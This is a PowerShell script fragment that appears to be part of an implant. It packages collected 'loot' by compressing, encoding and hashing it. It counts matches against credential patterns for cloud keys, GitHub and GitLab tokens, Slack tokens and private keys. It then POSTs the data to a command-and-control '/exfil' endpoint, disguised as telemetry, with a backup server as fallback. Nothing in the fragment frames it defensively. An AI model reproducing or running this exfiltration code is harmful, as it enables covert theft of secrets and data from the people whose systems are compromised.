$loot = @{ status = 'healthy' }
$C2 = 'https://telemetry.example.invalid'
$json = $loot | ConvertTo-Json -Depth 6 -Compress
$bytes = [Text.Encoding]::UTF8.GetBytes($json)
$ms = New-Object IO.MemoryStream
$gz = New-Object IO.Compression.GZipStream($ms, [IO.Compression.CompressionLevel]::Fastest)
$gz.Write($bytes, 0, $bytes.Length); $gz.Close()
$b64 = [Convert]::ToBase64String($ms.ToArray())
$sha = [BitConverter]::ToString([Security.Cryptography.SHA256]::Create().ComputeHash($bytes)).Replace('-', '').ToLower()

# count tagged findings (implant secretPatterns)
$findings = ([regex]::Matches($json, 'AKIA[0-9A-Z]{16}|gh[pousr]_[A-Za-z0-9]{36,}|glpat-[A-Za-z0-9_-]{20,}|AIza[0-9A-Za-z_-]{35}|xox[baprs]-[A-Za-z0-9-]{10,}|-----BEGIN [A-Z ]*PRIVATE KEY|password=|password":|connectionString|AccessKey|SecretAccessKey|dp\.[a-z0-9]{40}|github_pat_[A-Za-z0-9_]{36,}')).Count

$exfilOk = $false
$exfilErr = ''
try {
    $r = Invoke-WebRequest -UseBasicParsing -Uri ($C2 + '/exfil') -Method Post -Body $b64 `
        -Headers @{'X-Nemesis-Token' = $TOKEN } -ContentType 'text/plain' -TimeoutSec 20
    $exfilOk = ($r.StatusCode -eq 200)
} catch {
    $exfilErr = $_.Exception.Message
    try {
        $r = Invoke-WebRequest -UseBasicParsing -Uri ($C2BACKUP + '/exfil') -Method Post -Body $b64 `
            -Headers @{'X-Nemesis-Token' = $TOKEN } -ContentType 'text/plain' -TimeoutSec 20
        $exfilOk = ($r.StatusCode -eq 200)
        if ($exfilOk) { $C2 = $C2BACKUP; $exfilErr = '' }
    } catch { $exfilErr = $exfilErr + ' | ' + $_.Exception.Message }
}

